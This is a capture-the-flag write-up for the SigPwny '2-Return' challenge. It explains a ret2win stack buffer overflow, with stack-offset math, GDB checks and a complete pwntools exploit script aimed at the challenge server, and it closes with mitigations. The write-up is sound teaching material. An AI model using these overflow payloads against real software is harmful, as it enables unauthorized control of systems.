# SigPwny Pwn Challenge — 2-Return
## Return-to-Win (Ret2Win) | Stack-Based Buffer Overflow | Control-Flow Hijacking

## 1. Challenge Overview

This challenge introduces a classic binary exploitation technique known as **Return-to-Win (Ret2Win)**.

Unlike previous challenges where the objective was to overwrite a neighboring stack variable, this challenge requires us to overwrite the function's saved return address and redirect program execution to an existing function.

The binary contains a function named `print_flag()` that prints the flag. Our objective is to exploit a stack-based buffer overflow in `main()` to redirect execution to this function.

### Challenge Information

| Property | Value |
|---|---|
| Platform | SigPwny |
| Challenge | 2-Return |
| Category | Pwn / Binary Exploitation |
| Architecture | AMD64 |
| Endianness | Little Endian |
| Vulnerability | Stack-Based Buffer Overflow |
| Exploitation Technique | Return-to-Win |
| Exploit Primitive | Return Address Overwrite |
| Remote Host | `chal.sigpwny.com` |
| Remote Port | `1389` |
| Target Function | `print_flag()` |
| Target Address | `0x40121b` |
| Offset to Return Address | `40 bytes` |

---

## 2. Source Code Analysis

The challenge provides the following source code:

```c
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>

void setup() {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    setvbuf(stdin, NULL, _IONBF, 0);
}

void print_flag() {
    // This bypasses some recent security features in glibc
    // to simplify your exploit.
    __asm__("sub $0x8, %rsp");
    system("/bin/cat ./flag.txt");
}

int main() {
    char name[32];

    setup();

    puts("Hey, what's your name?");

    gets(name);

    printf("Nice to meet you, %s.\n", name);

    return 0;
}
```

### Identifying the Vulnerability

The vulnerable function is:

```c
gets(name);
```

The `gets()` function reads input from standard input without checking whether the input fits into the destination buffer.

Our destination buffer is:

```c
char name[32];
```

This buffer can store only 32 bytes, but `gets()` does not enforce this limit.

As a result, supplying more than 32 bytes allows us to write beyond the buffer's boundaries and overwrite adjacent stack memory.

This is a classic **stack-based buffer overflow**.

### Understanding the Win Function

The binary also contains:

```c
void print_flag() {
    __asm__("sub $0x8, %rsp");
    system("/bin/cat ./flag.txt");
}
```

This function executes:

```bash
/bin/cat ./flag.txt
```

Therefore, we do not need to inject shellcode, construct a ROP chain, or invoke a system call manually.

The function we need already exists inside the binary.

Our objective is simply to redirect execution to it.

This is exactly what the Ret2Win technique accomplishes.

---

## 3. Binary Security Analysis

Before constructing an exploit, we should inspect the binary's security properties.

Command:

```bash
checksec --file=./challenge
```

The challenge binary reports:

```text
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
SHSTK:    Enabled
IBT:      Enabled
Stripped: No
Debuginfo: Yes
```

### Security Mitigation Analysis

| Protection | Status | Explanation |
|---|---|---|
| RELRO | Partial | GOT protection is not fully enabled. |
| Stack Canary | Disabled | No stack canary protects the function's stack frame. |
| NX | Enabled | Stack memory is not executable. |
| PIE | Disabled | Binary code addresses remain fixed. |
| SHSTK | Enabled (reported) | Indicates shadow-stack-related ELF properties; runtime enforcement must be considered separately. |
| IBT | Enabled (reported) | Indirect Branch Tracking support is indicated. |
| Debug Symbols | Available | Useful for GDB analysis. |

### Why These Protections Matter

**No Stack Canary**

A stack canary normally detects certain stack overwrites before a function returns.

Since this binary has no stack canary, the overflow is not stopped by that protection.

**NX Enabled**

NX prevents execution of injected code in non-executable memory regions such as the stack.

However, our exploit does not require injected shellcode.

We reuse an existing executable function inside the binary.

Therefore, NX does not prevent this Ret2Win attack.

**PIE Disabled**

This is particularly important.

With PIE disabled, the executable's code addresses are fixed.

The target function will have the same virtual address across executions of this binary, assuming the same binary and execution environment.

This allows us to use the address discovered during static analysis directly in our payload.

**SHSTK and IBT**

The ELF reports SHSTK and IBT properties.

These are related to Intel Control-flow Enforcement Technology (CET).

Shadow Stack can protect return addresses against unauthorized modification when actually enforced by the runtime and hardware.

IBT validates certain indirect branch targets.

The presence of these properties in the binary does not, by itself, prove that every protection is actively enforced at runtime.

In this challenge, our local execution confirms that the return-address overwrite successfully redirects control flow.

---

## 4. Finding the Target Function

We need the address of `print_flag()`.

We can inspect the binary using:

```bash
objdump -d ./challenge
```

Or search for the symbol:

```bash
nm -n ./challenge | grep print_flag
```

The disassembly contains:

```asm
000000000040121b <print_flag>:
```

Therefore:

```text
print_flag() = 0x40121b
```

This is our target address.

### Why Do We Need This Address?

When `main()` finishes, the CPU executes the `ret` instruction.

Normally, `ret` retrieves the saved return address from the stack and transfers execution to that address.

If we overwrite that saved return address with:

```text
0x40121b
```

the CPU will transfer execution to `print_flag()` instead of returning to the original caller.

That is the fundamental idea behind Ret2Win.

---

## 5. Understanding the Stack Frame

Now we need to determine how many bytes are required to reach the saved return address.

We can inspect the disassembly of `main()`:

```bash
objdump -d ./challenge
```

Relevant instructions:

```asm
0000000000401239 <main>:
    401239: endbr64
    40123d: push   %rbp
    40123e: mov    %rsp,%rbp
    401241: sub    $0x20,%rsp

    ...

    40125e: lea    -0x20(%rbp),%rax
    401262: mov    %rax,%rdi
    401265: call   gets@plt

    ...

    40128a: leave
    40128b: ret
```

The important instruction is:

```asm
sub $0x20, %rsp
```

This allocates `0x20` bytes, or 32 bytes, for local stack storage.

The buffer is referenced using:

```asm
lea -0x20(%rbp), %rax
```

Therefore, the beginning of our buffer is located at:

```text
[rbp - 0x20]
```

The saved base pointer is located at:

```text
[rbp]
```

And the saved return address is located at:

```text
[rbp + 8]
```

### Stack Layout

The stack frame looks like this:

```text
Higher Memory Addresses
        |
        v
+-----------------------------+
|       Return Address        |  [rbp + 8]
|       8 bytes               |
+-----------------------------+
|       Saved RBP             |  [rbp]
|       8 bytes               |
+-----------------------------+
|                             |
|       Local Buffer          |
|       name[32]              |  [rbp - 0x20]
|                             |
+-----------------------------+
        |
        v
Lower Memory Addresses
```

The distance between the beginning of the buffer and the saved return address is:

```text
32 bytes (buffer)
+ 8 bytes (saved RBP)
----------------------
40 bytes
```

In hexadecimal:

```text
0x20 + 0x08 = 0x28
```

Therefore:

```text
Offset to Return Address = 40 bytes
```

This is the most important calculation in the exploit.

---

## 6. Calculating the Payload

Now that we know the offset and target address, constructing the payload is straightforward.

We need:

1. 40 bytes of padding to reach the saved return address.
2. The address of `print_flag()`.
3. A newline to terminate `gets()` input.

Conceptually:

```text
[ 40 bytes padding ][ print_flag address ]
```

Our target address is:

```text
0x40121b
```

Since the binary is AMD64, the return address occupies 8 bytes.

### Understanding Little Endian

The target address:

```text
0x000000000040121b
```

Must be represented in memory using Little Endian byte order.

The corresponding bytes are:

```text
1b 12 40 00 00 00 00 00
```

This is important because x86-64 systems use Little Endian representation.

For example:

```text
0x12345678
```

is stored as:

```text
78 56 34 12
```

We could manually construct the address bytes, but pwntools provides a much cleaner solution.

---

## 7. Building the Exploit with Pwntools

We use the `p64()` function from pwntools to pack our target address into an 8-byte Little Endian representation.

Install pwntools if necessary:

```bash
python3 -m pip install pwntools
```

The payload is:

```python
from pwn import *

offset = 40
win = 0x40121b

payload = b"A" * offset
payload += p64(win)
```

The expression:

```python
p64(win)
```

is equivalent to:

```python
b"\x1b\x12\x40\x00\x00\x00\x00\x00"
```

This makes the exploit easier to read and maintain.

---

## 8. Local Debugging with GDB

Before attacking the remote service, we should verify our payload locally.

First, generate a payload file:

```python
#!/usr/bin/env python3

from pwn import *

offset = 40
win = 0x40121b

payload = b"A" * offset + p64(win)

with open("payload.bin", "wb") as f:
    f.write(payload + b"\n")
```

Run the script:

```bash
python3 generate.py
```

Start GDB:

```bash
gdb ./challenge
```

Set a breakpoint immediately after `gets()`:

```gdb
break *0x40126a
```

Run the program with our payload:

```gdb
run < payload.bin
```

Now inspect the saved return address:

```gdb
p/x $rbp
```

```gdb
p/x $rbp+8
```

```gdb
x/gx $rbp+8
```

And inspect its individual bytes:

```gdb
x/8bx $rbp+8
```

### Expected Result

Our debugging session produced:

```text
(gdb) p/x $rbp
$1 = 0x7fffffffe340

(gdb) p/x $rbp+8
$2 = 0x7fffffffe348

(gdb) x/gx $rbp+8
0x7fffffffe348: 0x000000000040121b

(gdb) x/8bx $rbp+8
0x7fffffffe348:
0x1b  0x12  0x40  0x00
0x00  0x00  0x00  0x00
```

This confirms that the saved return address has been successfully overwritten with:

```text
0x40121b
```

Our payload is correctly positioned.

---

## 9. Understanding the Local Execution Result

When we continued execution in GDB:

```gdb
continue
```

We received:

```text
Nice to meet you, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.

[Detaching after vfork from child process ...]

/bin/cat: ./flag.txt: No such file or directory

Program received signal SIGSEGV, Segmentation fault.

0x4141414141414141 in ?? ()
```

At first glance, the segmentation fault might look like an exploit failure.

However, it actually demonstrates that our exploit successfully reached the target function.

Let's break down what happened.

### Step 1: The Return Address Was Overwritten

The saved return address contained:

```text
0x40121b
```

instead of the original return address.

### Step 2: Execution Reached print_flag()

The CPU executed the `ret` instruction at the end of `main()`.

Instead of returning normally, execution continued at:

```text
0x40121b
```

This is the beginning of `print_flag()`.

### Step 3: system() Was Executed

The function attempted to execute:

```bash
/bin/cat ./flag.txt
```

But the local challenge directory did not contain `flag.txt`.

Therefore, `cat` reported:

```text
/bin/cat: ./flag.txt: No such file or directory
```

This is expected behavior in our local environment.

### Step 4: Why Did We Get SIGSEGV?

After `print_flag()` finished, it executed its own `ret` instruction.

The next stack value was not a valid return address.

Our padding consisted of:

```text
A * 40
```

Therefore, the saved RBP was overwritten with:

```text
0x4141414141414141
```

When `print_flag()` returned, the CPU eventually attempted to transfer control to this invalid address.

That caused:

```text
SIGSEGV
```

This crash occurs after the desired function has already executed.

It does not invalidate the exploit.

---

## 10. Why Does print_flag() Contain sub $0x8, %rsp?

One interesting detail in this challenge is the following inline assembly:

```c
__asm__("sub $0x8, %rsp");
```

This instruction adjusts the stack pointer by eight bytes.

Why is this necessary?

On AMD64 Linux, the System V ABI defines stack alignment requirements for function calls.

Under the normal calling convention, a function is entered with:

```text
RSP % 16 = 8
```

This is a consequence of the caller's stack alignment and the return address pushed by `call`.

However, when we redirect execution using a `ret` instruction instead of a normal `call`, the stack state can differ from the state expected by an ordinary function entry.

The challenge author includes an explicit stack adjustment to accommodate the intended Ret2Win control-flow path and the subsequent call to:

```c
system("/bin/cat ./flag.txt");
```

This is particularly relevant because library functions may rely on ABI-compliant stack alignment.

It is a useful reminder:

**A successful control-flow hijack is not only about reaching the correct address; the stack state must also be compatible with the target function's expectations.**

---

## 11. Final Remote Exploit

After verifying the payload locally, we can attack the remote challenge.

Remote information:

```text
Host: chal.sigpwny.com
Port: 1389
```

The complete exploit script:

```python
#!/usr/bin/env python3

from pwn import *

# -----------------------------------------
# Configuration
# -----------------------------------------

HOST = "chal.sigpwny.com"
PORT = 1389

OFFSET = 40
WIN = 0x40121b

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"


# -----------------------------------------
# Exploit
# -----------------------------------------

def exploit():

    io = remote(HOST, PORT)

    # Construct the payload
    payload = b"A" * OFFSET
    payload += p64(WIN)

    # Send the payload
    io.sendline(payload)

    # Receive the remote output
    io.interactive()


if __name__ == "__main__":
    exploit()
```

Save the script as:

```text
exploit.py
```

Run:

```bash
python3 exploit.py
```

### Remote Exploitation Flow

```text
Connect to Remote Service
          |
          v
Send 40 Bytes of Padding
          |
          v
Overwrite Saved RBP
          |
          v
Overwrite Return Address
          |
          v
Return from main()
          |
          v
Jump to print_flag()
          |
          v
Execute system()
          |
          v
Read flag.txt
          |
          v
Receive Flag
```

The remote service contains the actual `flag.txt` file, so the same payload that failed to print a flag locally successfully retrieves it remotely.

---

## 12. Final Exploit Payload Breakdown

The final payload is:

```python
payload = b"A" * 40 + p64(0x40121b)
```

Its structure is:

| Component | Size | Purpose |
|---|---:|---|
| `b"A" * 40` | 40 bytes | Reach the saved return address |
| `p64(0x40121b)` | 8 bytes | Redirect execution to `print_flag()` |
| Newline | 1 byte | Terminate `gets()` input |

Total transmitted payload size:

```text
49 bytes
```

The newline is consumed by `gets()` and is not stored as part of the buffer contents. `gets()` then appends a null terminator.

An important detail is that the packed address contains null bytes:

```text
1b 12 40 00 00 00 00 00
```

This does not prevent the overwrite.

`gets()` reads input until a newline or EOF; it does not treat embedded null bytes as string terminators while reading. The null bytes are written into memory as part of the address.

The subsequent `%s` formatting in `printf()` stops displaying the name at the first null byte, but this does not undo the overwrite.

---

## 13. Exploitation Concepts Learned

This challenge demonstrates several fundamental binary exploitation concepts.

### Stack-Based Buffer Overflow

An unchecked input function allows data to exceed the allocated buffer size and overwrite adjacent stack memory.

### Saved Return Address Overwrite

The return address determines where execution continues after a function returns.

Overwriting it allows an attacker to redirect control flow.

### Return-to-Win

Instead of injecting new executable instructions, we reuse an existing function already present in the binary.

### Little Endian Address Encoding

AMD64 stores multi-byte values in Little Endian order.

Pwntools' `p64()` handles this conversion automatically.

### Static Address Reuse

With PIE disabled, function addresses remain fixed for the same executable.

This makes direct function-address redirection possible.

### GDB Stack Inspection

We used:

```gdb
p/x $rbp
x/gx $rbp+8
x/8bx $rbp+8
```

to inspect the stack frame and verify the overwritten return address.

### ABI Stack Alignment

Correct stack alignment matters when redirecting execution into functions that make further library calls.

---

## 14. Mitigations

The vulnerability exists because the program uses an unsafe input function:

```c
gets(name);
```

The first and most important fix is to remove `gets()`.

For example:

```c
fgets(name, sizeof(name), stdin);
```

This limits the number of bytes read into the buffer.

Additional defensive measures include:

- Enable stack canaries.
- Compile with PIE.
- Enable full RELRO.
- Keep NX enabled.
- Use compiler hardening options.
- Enable and enforce supported CET protections where appropriate.
- Validate input lengths.
- Avoid unsafe string-handling functions.

A typical hardened compilation command might look like:

```bash
gcc -O2 -fstack-protector-strong \
    -D_FORTIFY_SOURCE=2 \
    -fPIE -pie \
    -Wl,-z,relro,-z,now \
    -Wl,-z,noexecstack \
    challenge.c -o challenge
```

No single mitigation should be considered a complete solution. Secure coding practices and defense-in-depth are essential.

---

## 15. Key Takeaways

This challenge was an important step beyond simple stack-variable corruption.

In earlier exercises, we modified data stored on the stack to satisfy a condition.

Here, we modified something much more powerful:

**The saved return address.**

By controlling this value, we controlled where the CPU continued execution after `main()` returned.

The complete exploitation process was:

1. Identify the vulnerable `gets()` call.
2. Find the existing `print_flag()` function.
3. Determine its address: `0x40121b`.
4. Analyze the stack frame in assembly.
5. Calculate the return-address offset: 40 bytes.
6. Encode the target address using Little Endian.
7. Construct the payload using pwntools' `p64()`.
8. Verify the overwrite in GDB.
9. Execute the exploit against the remote service.
10. Redirect execution to `print_flag()` and retrieve the flag.

The most important lesson:

**We did not need to execute our own code. We simply made the program execute code that was already there.**

That is the essence of Return-to-Win exploitation.

---

## 16. References

- [Pwntools Documentation](https://docs.pwntools.com/)
- [GDB Documentation](https://sourceware.org/gdb/documentation/)
- [System V Application Binary Interface — AMD64](https://gitlab.com/x86-psABIs/x86-64-ABI)
- [Linux `gets()` Manual](https://man7.org/linux/man-pages/man3/gets.3.html)
- [Intel 64 and IA-32 Architectures Software Developer Manuals](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)

---

## Conclusion

**Challenge:** SigPwny — 2-Return  
**Technique:** Ret2Win  
**Architecture:** AMD64  
**Offset:** 40 bytes  
**Target:** `print_flag()`  
**Target Address:** `0x40121b`  
**Exploit Library:** Pwntools  
**Result:** Successfully exploited locally and remotely.

